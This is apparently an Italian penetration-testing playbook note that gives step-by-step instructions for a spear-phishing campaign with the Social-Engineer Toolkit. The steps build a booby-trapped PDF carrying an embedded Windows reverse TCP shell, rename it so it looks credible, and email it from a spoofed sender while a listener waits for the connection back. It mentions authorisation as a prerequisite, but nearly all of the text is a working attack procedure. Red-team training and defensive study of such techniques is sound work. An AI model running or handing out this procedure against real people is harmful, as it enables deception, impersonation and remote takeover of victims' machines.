---
tags: [playbook, cybersec, social-engineering]
prerequisites: [Autorizzazione formale nelle RoE, Connettività SMTP, Accesso root/sudo]
date: 2026-12-13
---

# 🎯 Campagna Spear-Phishing con FileFormat Payload (SET)

## 📋 Obiettivo e Prerequisiti
- **Scopo:** Generare un documento PDF contenente un eseguibile malevolo (*FileFormat Payload*), inviarlo via email spoofata a un target specifico e ottenere una *Reverse TCP Shell* all'apertura del file.
- **Prerequisiti:** Autorizzazione esplicita; server SMTP/relay disponibile; indirizzo IP e porta di ascolto raggiungibili dal target.

## 🔄 Flusso Operativo Passo-Passo

### Fase 1: Avvio e Selezione del Vettore Spear-Phishing
* **Strumento:** [[setoolkit]]
* **Azione:**
  ```bash
  setoolkit
  # Selezionare: 1 (Social-Engineering Attacks) -> 1 (Spear-Phishing Attack Vectors) -> 2 (Create a FileFormat Payload)
  ```
* **Risultato atteso:** Accesso alla lista degli exploit basati su formato file.

### Fase 2: Generazione del PDF Malevolo e Payload C2
* **Strumento:** [[setoolkit]] · [[msfconsole]]
* **Azione:**
  ```text
  # Selezionare: 13 (Adobe PDF Embedded EXE Social Engineering)
  # Selezionare: Use built-in BLANK PDF for attack
  # Selezionare: 1 (Windows Reverse TCP Shell)
  # Impostare LHOST (IP attaccante) e LPORT (es. 1337)
  # Selezionare: 2 per rinominare il file con un nome credibile
  ```
* **Risultato atteso:** File PDF malevolo generato e pronto per l'allegato.

### Fase 3: Configurazione Email, SMTP Spoofing e Listener
* **Strumento:** [[setoolkit]]
* **Azione:**
  ```text
  # Selezionare: 1 (E-Mail Attack Single Email Address) -> 2 (One-Time Use Email Template)
  # Inserire oggetto e corpo in plaintext, destinatario, mittente spoofato, server SMTP e porta (25)
  # Confermare l'avvio automatico del listener
  ```
* **Risultato atteso:** Email inviata al bersaglio e listener attivo in attesa della connessione inversa.

## 🔗 Riferimenti

- **Tool utilizzati:** [[setoolkit]] · [[msfconsole]]
- **Teoria sottostante:** [[tecniche-di-ingegneria-sociale]]
